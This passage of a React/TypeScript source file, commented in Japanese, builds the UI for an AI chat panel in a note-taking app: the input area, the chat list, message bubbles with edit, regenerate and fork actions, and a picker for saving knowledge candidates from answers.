                onGenerateKnowledgeCandidates={
                  onGenerateKnowledgeCandidates && msg.role === "assistant"
                    ? (onClaimsReady) => onGenerateKnowledgeCandidates(msg.content, onClaimsReady)
                    : undefined
                }
                onAdoptKnowledgeCandidates={onAdoptKnowledgeCandidates}
                sourceLinks={sourceLinks}
                onOpenWiki={onOpenWiki}
              />
            ))}
            {loading && <ThinkingIndicator chatId={activeChatId} since={messages[messages.length - 1]?.timestamp} />}
            {error && (
              <AiChatFailure
                error={error}
                info={errorInfo}
                // 送ったあとで失敗したとき（元のメッセージがある）だけ、最後の質問を同じ内容で送り直せる。
                // 送る前に止まった失敗（準備ができていない等）は発言を足していないので、ここで送り直すと
                // 前の質問を送ってしまう。回答の「再生成」と同じ経路で、発言は二重にならない
                onRetry={
                  errorInfo?.raw !== undefined && messages[messages.length - 1]?.role === "user"
                    ? () => {
                        const lastIndex = messages.length - 1;
                        const last = messages[lastIndex];
                        const question = last.attachments?.length ? stripAttachmentSuffix(last.content) : last.content;
                        onSubmit(question, last.attachments, scope, lastIndex, submitOptsOf(last.images, last.pythonAsk));
                      }
                    : undefined
                }
              />
            )}
            <div ref={messagesEndRef} />
          </div>

          {/* 入力エリア。ファイルを持ってきたら全体が画像の受け皿になる */}
          {/* 右下の丸（メモ・素材に入れる入口）が送信ボタンや範囲の切り替えに重ならないよう、入力欄ごとよけてもらう */}
          <div ref={dockAvoidRef} className="relative border-t border-border p-3" {...(acceptsImages ? imageInput.dropHandlers : {})}>
            <ChatImageDropOverlay visible={imageInput.dragging} withFiles={!!documents} />
            {/* 「参照しない」で AI に渡らない資料があることを、送る前から見えるようにする（0 件なら出ない） */}
            <AiExcludedSourcesNote className="-mt-2 mb-1.5" />
            {pythonAsk && <PythonAskChip key={pythonAsk.blockId} target={pythonAsk} />}
            <div role="status">
              {pythonAskGone && !pythonAsk && <p className="mb-2 text-xs text-muted-foreground">{t("python.askAi.gone")}</p>}
            </div>
            {/* 添付ノートバッジ */}
            {attachedNotes.length > 0 && (
              <div className="flex flex-wrap gap-1 mb-2">
                {attachedNotes.map((note) => {
                  const isAsset = note.kind === "asset";
                  const ChipIcon = isAsset ? (note.assetType === "url" ? LinkIcon : FileText) : note.isWiki ? Bot : AtSign;
                  return (
                    <span
                      key={note.id}
                      className={`inline-flex items-center gap-1 px-1.5 py-0.5 rounded text-xs max-w-[160px] ${
                        isAsset
                          ? "bg-sky-100 dark:bg-sky-900/30 text-sky-700 dark:text-sky-300"
                          : "bg-violet-100 dark:bg-violet-900/30 text-violet-700 dark:text-violet-300"
                      }`}
                    >
                      <ChipIcon size={9} className="shrink-0" />
                      <span className="truncate">{note.title}</span>
                      <button
                        onClick={() => setAttachedNotes((prev) => prev.filter((n) => n.id !== note.id))}
                        className="shrink-0 hover:text-destructive"
                      >
                        <X size={9} />
                      </button>
                    </span>
                  );
                })}
              </div>
            )}
            {/* メンション候補メニュー */}
            {mention.open && (
              <ChatMentionMenu suggestions={mention.suggestions} selectedIdx={mention.selectedIdx} onPick={mention.pick} />
            )}
            {/* 外部参照なのに Web 検索手段が無い構成への警告。入力の直上に出し、× で閉じられる */}
            {scope === "external" && webSearch === "missing" && !webSearchHintDismissed && (
              <div className="mb-2">
                <WebSearchMissingHint onDismiss={() => setWebSearchHintDismissed(true)} />
              </div>
            )}
            <ChatImageNotices
              error={imageInput.error}
              textOnlyModel={imageInput.images.length > 0 && imagesAccepted === false}
            />
            <UploadingChatFileChips files={imageInput.uploading} />
            <PendingChatImageStrip images={imageInput.images} onRemove={imageInput.remove} />
            <div className="flex gap-2">
              <Textarea
                ref={textareaRef}
                value={input}
                onChange={handleInputChange}
                {...compositionHandlers}
                onKeyDown={handleKeyDown}
                onPaste={acceptsImages ? imageInput.onPaste : undefined}
                placeholder={pythonAsk ? t(pythonAsk.hasCode ? "python.askAi.placeholder.fix" : "python.askAi.placeholder.write") : noteIndex ? `${t("aiChat.placeholder")}  ${t(mediaIndex ? "aiChat.mentionHintAssets" : "aiChat.mentionHint")}` : t("aiChat.placeholder")}
                disabled={loading}
                rows={2}
                className="flex-1 text-xs resize-none"
              />
              {loading && onStop ? (
                <Button
                  size="sm"
                  variant="outline"
                  onClick={onStop}
                  data-tooltip={t("aiChat.stop")}
                  aria-label={t("aiChat.stop")}
                  className="self-end"
                >
                  <Square size={12} className="fill-current" />
                </Button>
              ) : (
                <Button
                  size="sm"
                  onClick={() => void handleSubmit()}
                  disabled={loading || imageInput.busy || !input.trim()}
                  className="self-end"
                >
                  <Send size={12} />
                </Button>
              )}
            </div>
            {/* 3 セグメントのチップは縮まないため、320px 級の狭幅では 2 行目に折り返す */}
            <div className="text-xs text-muted-foreground mt-2 flex flex-wrap items-center justify-between gap-3">
              <span className="flex items-center gap-1.5">
                {acceptsImages && (
                  <ChatImageAttachButton onFiles={(files) => void imageInput.addFiles(files)} disabled={loading} withFiles={!!documents} />
                )}
                <VoiceInputButton onText={handleVoiceText} disabled={loading} className="-ml-1" />
                {!isTouchDevice() && t("aiChat.sendHint", { shortcut: formatShortcut(["mod", "Enter"], { macSeparator: "+" }) })}
              </span>
              {showScope && (
                <span className="ml-auto">
                  <GroundingScopeChip value={scope} onChange={setScope} />
                </span>
              )}
            </div>
          </div>
        </>
      )}
    </div>
  );
}

// チャット一覧ビュー
function ChatListView({
  chats,
  onSelect,
  onNewChat,
}: {
  chats: ScopeChat[];
  onSelect: (chatId: string) => void;
  onNewChat: () => void;
}) {
  const t = useT();
  return (
    <div className="flex-1 overflow-y-auto">
      <div className="px-3 py-2">
        <button
          onClick={onNewChat}
          className="w-full text-left px-3 py-2 rounded-lg border border-dashed border-border text-xs text-muted-foreground hover:text-foreground hover:border-foreground/30 transition-colors mb-2"
        >
          {t("aiChat.newChat")}
        </button>
        {[...chats].sort((a, b) => new Date(b.modifiedAt).getTime() - new Date(a.modifiedAt).getTime()).map((chat) => {
          const isPageChat = chat.scopeType === "page";
          const scopeLabel = isPageChat
            ? t("aiChat.pageScope")
            : chat.scopeBlockId ? chat.scopeBlockId.slice(0, 8) : "";
          const firstUserMsg = chat.messages.find((m) => m.role === "user");
          const preview = stripAttachmentSuffix(firstUserMsg?.content ?? "").slice(0, 60) || t("aiChat.emptyChat");
          // 一覧（ノート・ナレッジ・素材）と同じ `YYYY-MM-DD HH:MM`。
          // 以前は "ja-JP" 固定で、英語 UI でも日本語の日付表記になっていた
          const date = formatDateTime(chat.modifiedAt);
          return (
            <button
              key={chat.id}
              onClick={() => onSelect(chat.id)}
              className="w-full text-left px-3 py-2 rounded-lg hover:bg-background transition-colors mb-1"
            >
              <div className="flex items-center gap-1.5 mb-0.5">
                {scopeLabel && <span className={`text-xs font-medium truncate ${isPageChat ? "text-emerald-600" : "text-violet-600"}`}>{scopeLabel}</span>}
                {chat.forkedFrom && (
                  <span
                    className="inline-flex items-center gap-0.5 text-xs text-muted-foreground shrink-0"
                  >
                    <GitFork size={9} />
                    {t("aiChat.forkedFrom")}
                  </span>
                )}
                <span className="text-xs text-muted-foreground ml-auto shrink-0">{date}</span>
              </div>
              <div className="text-sm text-foreground/70 truncate">{preview}</div>
              <div className="text-xs text-muted-foreground">{t("aiChat.messageCount", { count: String(chat.messages.length) })}</div>
            </button>
          );
        })}
      </div>
    </div>
  );
}

// チャットバブルコンポーネント
// standalone-chat の会話画面（StandaloneChatView）からも再利用するため export する。
// 呼び出し側を増やすためだけの変更で、中身・既存の呼び出しは変えていない。
export function ChatBubble({
  message,
  busy,
  onInsert,
  onReplace,
  onEditResend,
  onRegenerate,
  onFork,
  onDerive,
  onMakePlan,
  onSaveAsAnswer,
  onGenerateKnowledgeCandidates,
  onAdoptKnowledgeCandidates,
  sourceLinks,
  onOpenWiki,
  onComposeMessage,
  onKeepAppPanel,
  onKeepDiagram,
  onKeepHtml,
  onKeepPython,
  keepHtmlKind,
  htmlReplace,
  htmlDraft,
  streaming,
}: {
  message: ChatMessage;
  /** 回答の中の Mermaid の図をノートに残す（題は回答の最初の見出し。無ければ null）。渡さなければボタンを出さない */
  onKeepDiagram?: (source: string, title: string | null) => Promise<void>;
  /** 回答の中の ```html を動かして見たあと、ノートに残す（題は回答の最初の見出し。無ければ null）。渡さなければボタンを出さない */
  onKeepHtml?: (source: string, title: string | null) => Promise<void>;
  /** 残す先の言い方: "note"（ノートに残す。既定）／"newNote"（新しいノートに。ノートなしのチャット） */
  keepHtmlKind?: KeepHtmlKind;
  /** 回答の中の ```python を Python ブロックとしてノートに入れる（渡さなければボタンを出さない。keepHtmlKind と同じ言い方になる） */
  onKeepPython?: (code: string) => Promise<void>;
  /** 同じ名前のカスタムブロックの置き換え（ノートの横のチャットだけ。渡さなければ出さない） */
  htmlReplace?: HtmlReplaceHandlers;
  /** ブロックへ届けた下書きの口（ノートの横のチャットだけ。渡さなければ出さない） */
  htmlDraft?: HtmlDraftHandlers;
  /** この回答がまだ書き終わっていない（Mermaid はコードのまま出し、書き終わってから図にする） */
  streaming?: boolean;
  /** MCP Apps のパネルから来たメッセージを、この画面の入力欄に入れる（無い画面ではパネルへエラーを返す） */
  onComposeMessage?: (text: string) => void;
  /** パネルをノート（またはノートなしのチャットでは新しいノート）に残す。渡さなければボタンを出さない */
  onKeepAppPanel?: (panel: ChatAppPanel) => Promise<void>;
  /** AI 実行中（編集・再実行・分岐を無効化する） */
  busy?: boolean;
  onInsert?: (markdown: string) => void | Promise<void>;
  onReplace?: (markdown: string) => void | Promise<void>;
  /** user メッセージを編集して再実行する（それ以降の会話は破棄される） */
  onEditResend?: (newText: string) => void;
  /** この回答を破棄して同じ質問で生成し直す */
  onRegenerate?: () => void;
  /** このメッセージまでを引き継いだ新チャットに分岐する */
  onFork?: () => void;
  onDerive?: () => void | Promise<void>;
  /** この回答の提案から計画ノート＋工程ノートを作る */
  onMakePlan?: () => void;
  /** この回答をナレッジ層の「回答」ページとして保存する。成功したら新規ページ id を返す */
  onSaveAsAnswer?: () => Promise<string | null>;
  onGenerateKnowledgeCandidates?: (
    onClaimsReady?: (claims: KnowledgeCandidate[]) => void,
  ) => Promise<KnowledgeCandidate[]>;
  onAdoptKnowledgeCandidates?: (candidates: KnowledgeCandidate[]) => Promise<void>;
  sourceLinks?: SourceLinkHandlers;
  /** 保存した回答ページを開く（トーストの「開く」導線用） */
  onOpenWiki?: (wikiId: string) => void;
}) {
  const t = useT();
  // components は描画のたびに作り直すと React が子を作り直し、押して読み込んだ画像が枠に戻る。
  // 引用の開き先は親の描画のたびに変わるので、ref で渡して作り直さない（作り直すと、開いた小窓が
  // 消えたり、マウスの下で開き直したりする）
  const sourceLinksRef = useRef(sourceLinks);
  sourceLinksRef.current = sourceLinks;
  const answerRef = useRef<ReturnType<typeof prepareAnswerCitations> | null>(null);
  // Mermaid の図は、書き終わった回答のコードブロックだけ。ノートに残すときの題は回答の最初の見出し
  const keepTitle = useMemo(() => firstHeadingOf(message.content), [message.content]);
  const closedHtml = useMemo(() => new Set(htmlFencesOf(message.content)), [message.content]);
  // 閉じた囲みのある Python のコード（書いている途中の断片には「入れる」を出さない）
  const closedPython = useMemo(() => new Set(pythonFencesOf(message.content)), [message.content]);
  // 引用は論文の形で見せる（本文は [1]、末尾に参考一覧）。保存してある本文は変えない
  const answer = useMemo(
    () => (message.role === "assistant" ? prepareAnswerCitations(stripDisplayMarkers(message.content), message.citations) : null),
    [message.role, message.content, message.citations],
  );
  answerRef.current = answer;
  const markdownComponents = useMemo(
    () =>
      buildMarkdownComponents(() => sourceLinksRef.current, {
        citationMarks: () => answerRef.current?.marks ?? [],
        diagrams: !streaming && message.role === "assistant",
        onKeepDiagram: onKeepDiagram ? (source) => onKeepDiagram(source, keepTitle) : undefined,
        // ```html は 1 行のカードにする。書いている途中は「HTML を書いています…」だけ（実行・残すは書き終わってから）
        htmlPreviews: message.role === "assistant",
        // 「書いています…」は、書いている途中の回答の、まだ閉じていない囲みだけ
        // （loading はほかの run にも引きずられるので、閉じた囲みの完了済みの回答は書いている途中にしない）
        isHtmlStreaming: (source: string) => !!streaming && !closedHtml.has(source),
        onKeepHtml: onKeepHtml ? (source) => onKeepHtml(source, keepTitle) : undefined,
        keepHtmlKind,
        htmlReplace,
        htmlDraft,
        onKeepPython: message.role === "assistant" ? onKeepPython : undefined,
        keepPythonKind: keepHtmlKind === "newNote" ? "newNote" : "note",
        isPythonClosed: (source: string) => closedPython.has(source),
      }),
    [streaming, message.role, onKeepDiagram, onKeepHtml, onKeepPython, keepHtmlKind, htmlReplace, htmlDraft, keepTitle, closedHtml, closedPython],
  );
  const isUser = message.role === "user";
  const hasMakeKnowledge = !!onGenerateKnowledgeCandidates;
  // 「置き換え」「ノートに挿入」を押してから入るまで（名前を書庫に寄せている間）。二度押しを止める
  const [applying, setApplying] = useState<null | "insert" | "replace" | "derive">(null);
  const runApply = (kind: "insert" | "replace" | "derive", fn: () => void | Promise<void>) => {
    if (applying) return;
    setApplying(kind);
    Promise.resolve()
      .then(fn)
      .catch((err) => console.warn("[chat] 回答をノートに入れられなかった", err))
      .finally(() => setApplying(null));
  };
  // user メッセージの編集状態（編集&再実行）
  const [editing, setEditing] = useState(false);
  const [draft, setDraft] = useState("");
  const startEdit = () => {
    // 添付参照があるメッセージは表示用サフィックス（📎 行）を除いた生の質問文から
    // 編集を始める（再送時に handleAiChatSubmit がサフィックスを付け直す）。
    // 添付参照の無い旧メッセージは content をそのまま使う。
    setDraft(
      message.attachments?.length
        ? stripAttachmentSuffix(message.content)
        : message.content,
    );
    setEditing(true);
  };
  const submitEdit = () => {
    const trimmed = draft.trim();
    if (!trimmed || busy) return;
    setEditing(false);
    onEditResend?.(trimmed);
  };
  // 「ナレッジにする」候補生成・選択フローの状態（バブル単位）。
  // 1 ボタンで 知見 + 洞察 を 1 リストに混ぜて出す。知見は即表示し、洞察は後から追加（progressive）。
  //   phase:      null / "claims"（知見抽出中） / "atoms"（洞察生成中、知見は表示済み）
  //   candidates: 提示中の候補一覧（null = 未生成 or 折りたたみ済み）
  //   selected:   採用する候補の key 集合（既定で全選択）
  //   adopting:   保存処理中
  //   done:       保存完了表示（件数）
  //   empty:      候補ゼロのときの一時メッセージ
  const [phase, setPhase] = useState<null | "claims" | "atoms">(null);
  const [candidates, setCandidates] = useState<KnowledgeCandidate[] | null>(null);
  const [selected, setSelected] = useState<Set<string>>(new Set());
  const [adopting, setAdopting] = useState(false);
  const [done, setDone] = useState<null | { count: number }>(null);
  const [empty, setEmpty] = useState(false);

  // 「ナレッジに残す」（answer 保存）の状態。バブル単位・保存後は id を保持して「開く」を出す。
  const [savingAnswer, setSavingAnswer] = useState(false);
  const [savedAnswerId, setSavedAnswerId] = useState<string | null>(null);
  const handleSaveAsAnswer = async () => {
    if (!onSaveAsAnswer || savingAnswer) return;
    setSavingAnswer(true);
    try {
      const id = await onSaveAsAnswer();
      if (id) setSavedAnswerId(id);
    } finally {
      setSavingAnswer(false);
    }
  };

  const handleGenerate = async () => {
    if (!onGenerateKnowledgeCandidates || phase) return;
    setPhase("claims");
    setEmpty(false);
    setDone(null);
    setCandidates(null);
    let claimKeys = new Set<string>();
    try {
      const all = await onGenerateKnowledgeCandidates((claims) => {
        // 知見候補ができた時点で即表示（洞察生成を待たせない）。
        claimKeys = new Set(claims.map((c) => c.key));
        setCandidates(claims);
        setSelected(new Set(claims.map((c) => c.key))); // 既定で全選択
        setPhase("atoms");
      });
      if (all.length === 0) {
        setEmpty(true);
        setCandidates(null);
      } else {
        setCandidates(all);
        // 知見の選択状態はユーザー操作を尊重し、後から来た洞察は既定で選択に足す。
        setSelected((prev) => {
          const next = new Set(prev);
          for (const c of all) if (!claimKeys.has(c.key)) next.add(c.key);
          return next;
        });
      }
    } catch {
      // 失敗時は何も出さず、ボタンを再度押せる状態に戻す
      setEmpty(false);
      setCandidates(null);
    } finally {
      setPhase(null);
    }
  };

  const toggleSelected = (key: string) => {
    setSelected((prev) => {
      const next = new Set(prev);
      if (next.has(key)) next.delete(key);
      else next.add(key);
      return next;
    });
  };

  const handleAdopt = async () => {
    if (!onAdoptKnowledgeCandidates || !candidates || adopting) return;
    const chosen = candidates.filter((c) => selected.has(c.key));
    if (chosen.length === 0) return;
    setAdopting(true);
    try {
      await onAdoptKnowledgeCandidates(chosen);
      setDone({ count: chosen.length });
      setCandidates(null);
    } catch {
      // 失敗時は候補一覧を残して再試行可能にする
    } finally {
      setAdopting(false);
    }
  };

  const handleCancel = () => {
    setCandidates(null);
    setSelected(new Set());
  };
  // 表示用にノイズを除去する（生データは message.content に残し、ノート挿入時はそちらを使う）:
  //   - [[label:xxx]]      … ノート挿入時に消費する PROV ラベルマーカー
  //   - [[m]]X[[/m]] 等    … PROV inline label（material / tool / activity / output）。
  //                          BlockNote に貼られた時にスタイル付けされるが、人間の閲覧時はノイズ。
  const displayContent = isUser
    ? message.content
    : answer?.text ?? message.content;
  return (
    <div className={`flex flex-col ${isUser ? "items-end" : "items-start"}`}>
      {isUser && message.images && message.images.length > 0 && <ChatMessageImages images={message.images} />}
      {isUser && editing ? (
        <div className="w-full max-w-[90%] flex flex-col gap-1">
          {message.attachments && message.attachments.length > 0 && (
            <div className="text-xs text-muted-foreground">
              <Paperclip size={11} aria-hidden className="mr-1 inline-block align-[-2px]" />
              {t("aiChat.editAttachmentsNote", {
                titles: message.attachments.map((a) => a.title).join(", "),
              })}
            </div>
          )}
          <Textarea
            value={draft}
            onChange={(e) => setDraft(e.target.value)}
            onKeyDown={(e) => {
              if (e.key === "Enter" && (e.metaKey || e.ctrlKey)) {
                e.preventDefault();
                submitEdit();
              }
              if (e.key === "Escape") {
                e.preventDefault();
                setEditing(false);
              }
            }}
            autoFocus
            rows={3}
            className="text-xs resize-none"
          />
          <div className="gph-answer-actions flex items-center gap-1 justify-end">
            <span className="mr-auto text-xs text-muted-foreground">
              {t("aiChat.editDiscardNote")}
              {message.images && message.images.length > 0 && ` ${t("chatImages.editNote")}`}
            </span>
            <button
              onClick={() => setEditing(false)}
              className="px-1.5 py-0.5 text-xs text-muted-foreground hover:text-foreground rounded hover:bg-muted transition-colors"
            >
              {t("aiChat.cancelEdit")}
            </button>
            <button
              onClick={submitEdit}
              disabled={!draft.trim() || busy}
              className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-violet-600 hover:text-violet-700 rounded hover:bg-violet-50 transition-colors font-medium disabled:opacity-50"
            >
              <Send size={10} />
              {t("aiChat.editAndResend")}
            </button>
          </div>
        </div>
      ) : (
        <div
          className={`rounded-lg px-3 py-2 text-sm max-w-[90%] leading-relaxed ${
            isUser ? "whitespace-pre-wrap" : ""
          } ${
            isUser
              ? "bg-primary text-primary-foreground"
              : "bg-muted text-foreground"
          }`}
        >
          {isUser ? (
            <UserMessageText content={displayContent} attachments={message.attachments} />
          ) : (
            <ReactMarkdown
              remarkPlugins={[remarkGfm, remarkStripCjkBoldMarks]}
              rehypePlugins={[rehypeSupSub, [rehypeCitationMarks, answer?.marks ?? []]]}
              components={markdownComponents}
            >
              {markCjkBold(displayContent)}
            </ReactMarkdown>
          )}
          {answer && (
            <CitationReferences
              references={answer.references}
              targetOf={(r) => citationTarget(sourceLinks, r)}
            />
          )}
        </div>
      )}
      {isUser && !editing && message.pythonAsk?.context && <PythonAskSent context={message.pythonAsk.context} />}
      {!isUser && message.toolSteps && message.toolSteps.length > 0 && (
        <ToolStepsDetails steps={message.toolSteps} />
      )}
      {!isUser && message.editProposals && message.editProposals.length > 0 && (
        <EditProposalList proposals={message.editProposals} onOpenNote={sourceLinks?.onOpenNote} />
      )}
      {!isUser && validChatAppPanels(message.appPanels).length > 0 && (
        <>
          {validChatAppPanels(message.appPanels).map((panel, i) => (
            <Fragment key={`${panel.server}:${panel.resourceUri}:${i}`}>
              <McpAppPanel panel={panel} onComposeMessage={onComposeMessage} />
              {/* 結果を載せていないパネルは、ノートに残しても描けないので出さない */}
              {onKeepAppPanel && !panel.resultOmitted && <KeepPanelButton onKeep={() => onKeepAppPanel(panel)} />}
            </Fragment>
          ))}
        </>
      )}
      {isUser && !editing && onEditResend && (
        <div className="gph-answer-actions mt-1 flex gap-0.5">
          <button
            onClick={startEdit}
            disabled={busy}
            data-tooltip={t("aiChat.editMessage")}
            aria-label={t("aiChat.editMessage")}
            className="p-1 rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors disabled:opacity-50"
          >
            <Pencil size={10} />
          </button>
        </div>
      )}
      {!isUser && (onInsert || onReplace || onDerive || onMakePlan || onSaveAsAnswer || hasMakeKnowledge || onRegenerate || onFork) && (
        <div className="gph-answer-actions mt-1 w-full max-w-[95%] flex flex-col gap-1">
          <div className="flex gap-1 flex-wrap">
            {onReplace && (
              <button
                onClick={() => runApply("replace", () => onReplace(message.content))}
                disabled={applying !== null}
                aria-busy={applying === "replace"}
                className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-blue-600 hover:text-blue-700 rounded hover:bg-blue-50 transition-colors font-medium disabled:opacity-60 disabled:cursor-default"
              >
                {applying === "replace" ? <Loader2 size={10} className="animate-spin" /> : <Replace size={10} />}
                {t("aiChat.replaceInNote")}
              </button>
            )}
            {onInsert && (
              <button
                onClick={() => runApply("insert", () => onInsert(message.content))}
                disabled={applying !== null}
                aria-busy={applying === "insert"}
                className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-muted-foreground hover:text-foreground rounded hover:bg-muted transition-colors disabled:opacity-60 disabled:cursor-default"
              >
                {applying === "insert" ? <Loader2 size={10} className="animate-spin" /> : <FileDown size={10} />}
                {t("aiChat.insertToNote")}
              </button>
            )}
            {onDerive && (
              <button
                onClick={() => runApply("derive", onDerive)}
                disabled={applying !== null}
                aria-busy={applying === "derive"}
                className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-muted-foreground hover:text-foreground rounded hover:bg-muted transition-colors disabled:opacity-60 disabled:cursor-default"
              >
                {applying === "derive" ? <Loader2 size={10} className="animate-spin" /> : <FilePlus size={10} />}
                {t("aiChat.deriveAsNote")}
              </button>
            )}
            {onSaveAsAnswer && !savedAnswerId && (
              <button
                onClick={handleSaveAsAnswer}
                disabled={savingAnswer}
                className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-muted-foreground hover:text-foreground rounded hover:bg-muted transition-colors disabled:opacity-50"
              >
                {savingAnswer ? <Loader2 size={10} className="animate-spin" /> : <BookMarked size={10} />}
                {t("aiChat.saveAsAnswer")}
              </button>
            )}
            {savedAnswerId && (
              <span className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-emerald-700 font-medium">
                <Check size={10} />
                {t("aiChat.answerSaved")}
                {onOpenWiki && (
                  <button
                    onClick={() => onOpenWiki(savedAnswerId)}
                    className="underline decoration-dotted underline-offset-2 hover:text-emerald-900"
                  >
                    {t("aiChat.answerSavedOpen")}
                  </button>
                )}
              </span>
            )}
            {hasMakeKnowledge && !done && !candidates && (
              <KnowledgeButton
                icon={<Sparkles size={10} />}
                label={t("aiChat.makeKnowledge")}
                busy={phase === "claims"}
                onClick={handleGenerate}
              />
            )}
            {phase === "claims" && (
              <span className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-muted-foreground">
                <Loader2 size={10} className="animate-spin" />
                {t("aiChat.generatingClaims")}
              </span>
            )}
            {done && (
              <span className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-emerald-700 font-medium">
                <Check size={10} />
                {t("aiChat.candidatesSaved", { n: String(done.count) })}
              </span>
            )}
            {/* 回答に付く操作（再生成・分岐）は、同じ回答の「ナレッジに残す」の隣に並べる。
                以前は ml-auto で行の右端に押し出していたが、幅の広い画面（ノートに紐づかない
                チャットの全画面）では本文から離れて浮いて見えた。 */}
            {/* 実験計画ノートにするは、使う人が限られる（ナレッジに残す方が多い）ので、文字のボタンに
                並べず、再生成・分岐と同じアイコンだけの控えめな操作として後ろに置く。説明はツールチップ */}
            {(onRegenerate || onFork || onMakePlan) && (
              <span className="flex gap-0.5">
                {onRegenerate && (
                  <button
                    onClick={onRegenerate}
                    disabled={busy}
                    data-tooltip={t("aiChat.regenerate")}
                    aria-label={t("aiChat.regenerate")}
                    className="p-1 rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors disabled:opacity-50"
                  >
                    <RotateCcw size={10} />
                  </button>
                )}
                {onFork && (
                  <button
                    onClick={onFork}
                    disabled={busy}
                    data-tooltip={t("aiChat.forkFromHere")}
                    aria-label={t("aiChat.forkFromHere")}
                    className="p-1 rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors disabled:opacity-50"
                  >
                    <GitFork size={10} />
                  </button>
                )}
                {onMakePlan && (
                  <button
                    onClick={onMakePlan}
                    data-tooltip={t("aiChat.makePlanNoteTitle")}
                    aria-label={t("aiChat.makePlanNote")}
                    className="p-1 rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors"
                  >
                    <ClipboardList size={10} />
                  </button>
                )}
              </span>
            )}
          </div>
          {empty && (
            <div className="text-xs text-muted-foreground px-1.5 py-0.5">
              {t("aiChat.candidatesEmpty")}
            </div>
          )}
          {candidates && (
            <CandidatePicker
              candidates={candidates}
              loadingMore={phase === "atoms"}
              selected={selected}
              adopting={adopting}
              onToggle={toggleSelected}
              onSelectAll={() => setSelected(new Set(candidates.map((c) => c.key)))}
              onClearAll={() => setSelected(new Set())}
              onAdopt={handleAdopt}
              onCancel={handleCancel}
            />
          )}
        </div>
      )}
    </div>
  );
}

// 「ナレッジにする」ボタン。押すと候補生成パイプラインが走るため、生成中はスピナー + disable。
function KnowledgeButton({
  icon,
  label,
  busy,
  onClick,
}: {
  icon: ReactNode;
  label: string;
  busy: boolean;
  onClick: () => void;
}) {
  return (
    <button
      onClick={onClick}
      disabled={busy}
      className="flex items-center gap-1 px-1.5 py-0.5 text-xs text-emerald-700 hover:text-emerald-800 rounded hover:bg-emerald-50 transition-colors font-medium disabled:opacity-50 disabled:cursor-not-allowed disabled:hover:bg-transparent"
    >
      {busy ? <Loader2 size={10} className="animate-spin" /> : icon}
      {label}
    </button>
  );
}

// 候補ごとの kind バッジ（知見 / 洞察）。押す前に二択を迫らず、候補に出てから種別を示す。
function KindBadge({ kind }: { kind: "claim" | "atom" }) {
  const t = useT();
  const isClaim = kind === "claim";
  return (
    <span
      className={`shrink-0 inline-flex items-center gap-0.5 px-1 py-px rounded text-[10px] font-medium ${
        isClaim
          ? "bg-emerald-100 text-emerald-700 dark:bg-emerald-900/40 dark:text-emerald-300"
          : "bg-violet-100 text-violet-700 dark:bg-violet-900/40 dark:text-violet-300"
      }`}
    >
      {isClaim ? <Lightbulb size={9} /> : <Sparkles size={9} />}
      {t(isClaim ? "wikiList.kindClaim" : "wikiList.kindAtom")}
    </span>
  );
}

// 候補の複数選択 UI。押した「ナレッジにする」の直下にインライン展開し、
// 知見 + 洞察を 1 リストにバッジ付きで混ぜ、選んだ候補だけを保存する（既定で全選択）。
function CandidatePicker({
  candidates,
  loadingMore,
  selected,
  adopting,
  onToggle,
  onSelectAll,
  onClearAll,
  onAdopt,
  onCancel,
}: {
  candidates: KnowledgeCandidate[];
  loadingMore: boolean;
  selected: Set<string>;
  adopting: boolean;
  onToggle: (key: string) => void;
  onSelectAll: () => void;
  onClearAll: () => void;
  onAdopt: () => void;
  onCancel: () => void;
}) {
  const t = useT();
  const count = selected.size;
  return (
    <div className="w-full rounded-lg border border-emerald-200 dark:border-emerald-900/50 bg-emerald-50/50 dark:bg-emerald-950/20 p-2 flex flex-col gap-1.5">
      <div className="flex items-center justify-between gap-2">
        <span className="text-xs font-semibold text-emerald-800 dark:text-emerald-300">
          {t("aiChat.candidatesTitle")}
        </span>
        <div className="flex gap-2 text-[11px] shrink-0">
          <button onClick={onSelectAll} disabled={adopting} className="text-emerald-700 hover:underline disabled:opacity-50">
            {t("aiChat.candidatesSelectAll")}
          </button>
          <button onClick={onClearAll} disabled={adopting} className="text-muted-foreground hover:underline disabled:opacity-50">
            {t("aiChat.candidatesClearAll")}
          </button>
        </div>
      </div>
      <ul className="flex flex-col gap-1">
        {candidates.map((c) => {
          const checked = selected.has(c.key);
          return (
            <li key={c.key}>
              <label
                className={`flex gap-2 items-start rounded-md p-1.5 cursor-pointer transition-colors ${
                  checked
                    ? "bg-white dark:bg-emerald-950/40 border border-emerald-200 dark:border-emerald-900/60"
                    : "border border-transparent hover:bg-white/60 dark:hover:bg-emerald-950/20"
                }`}
              >
                <input
                  type="checkbox"
                  checked={checked}
                  onChange={() => onToggle(c.key)}
                  disabled={adopting}
                  className="mt-0.5 accent-emerald-600"
                />
                <span className="flex flex-col min-w-0 gap-0.5">
                  <span className="flex items-center gap-1.5 min-w-0">
                    <KindBadge kind={c.kind} />
                    <span className="text-xs font-medium text-foreground break-words min-w-0">{c.title}</span>
                  </span>
                  {c.preview && (
                    <span className="text-[11px] text-muted-foreground line-clamp-2">{c.preview}</span>
                  )}
                </span>
              </label>
            </li>
          );
        })}
        {loadingMore && (
          <li className="flex items-center gap-1 px-1.5 py-1 text-[11px] text-muted-foreground">
            <Loader2 size={10} className="animate-spin" />
            {t("aiChat.generatingInsights")}
          </li>
        )}
      </ul>
      <div className="flex gap-2 items-center pt-0.5">
        <button
          onClick={onAdopt}
          disabled={count === 0 || adopting}
          className="flex items-center gap-1 px-2 py-0.5 text-xs rounded bg-emerald-600 text-white dark:text-emerald-950 font-medium hover:bg-emerald-700 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
        >
          {adopting && <Loader2 size={10} className="animate-spin" />}
          {count > 0 ? t("aiChat.candidatesSave", { n: String(count) }) : t("aiChat.candidatesSaveNone")}
        </button>
        <button
          onClick={onCancel}
          disabled={adopting}
          className="px-2 py-0.5 text-xs rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors disabled:opacity-50"
        >
